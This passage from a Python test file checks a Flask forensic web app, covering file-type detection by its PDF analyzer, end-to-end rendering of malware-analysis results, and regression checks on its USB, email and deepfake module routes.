    with tempfile.NamedTemporaryFile(suffix=".docx", delete=False) as f:
        f.write(pdf_bytes)
        f_path = f.name
    try:
        pdf_an = PDFAnalyzer()
        office_an = OfficeAnalyzer()
        # Even with declared .docx extension, actual PDF bytes enable PDF analyzer
        assert pdf_an.can_analyze(f_path, {"detected_file_type": "PDF 1.7", "extension": ".docx"}) is True
    finally:
        if os.path.exists(f_path):
            os.unlink(f_path)


def test_integration_full_results_rendering():
    """37. End-to-end intake processes PDF & Office files and renders HTML dossier successfully."""
    pdf_bytes = build_pdf_with_uri()
    storage = FileStorage(stream=io.BytesIO(pdf_bytes), filename="web_audit.pdf")

    record = process_file_intake(storage, user_id=1)
    assert record.scan_id is not None
    full_data = record.get_result_data()

    assert "pdf" in full_data
    assert "office" in full_data
    assert "yara" in full_data

    # Verify dossier page renders HTTP 200 with test client
    with app.test_client() as client:
        # Mock logged-in user session
        with client.session_transaction() as sess:
            sess["_user_id"] = "1"
            sess["user_id"] = 1

        with mock.patch("flask_login.utils._get_user") as mock_user:
            mock_user_obj = mock.MagicMock()
            mock_user_obj.is_authenticated = True
            mock_user_obj.id = 1
            mock_user.return_value = mock_user_obj

            resp = client.get(f"/malware-analysis/result/{record.scan_id}")
            assert resp.status_code == 200
            html = resp.data.decode("utf-8")
            assert "PDF Static Analysis" in html
            assert "YARA Static Pattern Detection" in html
            # Ensure PE section is NOT rendered for a PDF
            assert "PE Architecture" not in html


# =========================================================================
# 5. REGRESSION INVARIANTS: MODULES 1, 2, 3
# =========================================================================

def test_regression_modules_1_2_3_invariants():
    """38. Regression test: Modules 1, 2, and 3 routes and functions remain intact."""
    with app.test_client() as client:
        # Authentication landing page
        resp_login = client.get("/login")
        assert resp_login.status_code in (200, 302)

        # Dashboard
        with client.session_transaction() as sess:
            sess["_user_id"] = "1"
            sess["user_id"] = 1

        with mock.patch("flask_login.utils._get_user") as mock_user:
            mock_user_obj = mock.MagicMock()
            mock_user_obj.is_authenticated = True
            mock_user_obj.id = 1
            mock_user.return_value = mock_user_obj

            # Module 1 route check
            resp_m1 = client.get("/usb-forensic")
            assert resp_m1.status_code in (200, 302, 308)

            # Module 2 route check
            resp_m2 = client.get("/email-forensic")
            assert resp_m2.status_code in (200, 302, 308)

            # Module 3 route check
            resp_m3 = client.get("/deepfake")
            assert resp_m3.status_code in (200, 302, 308)
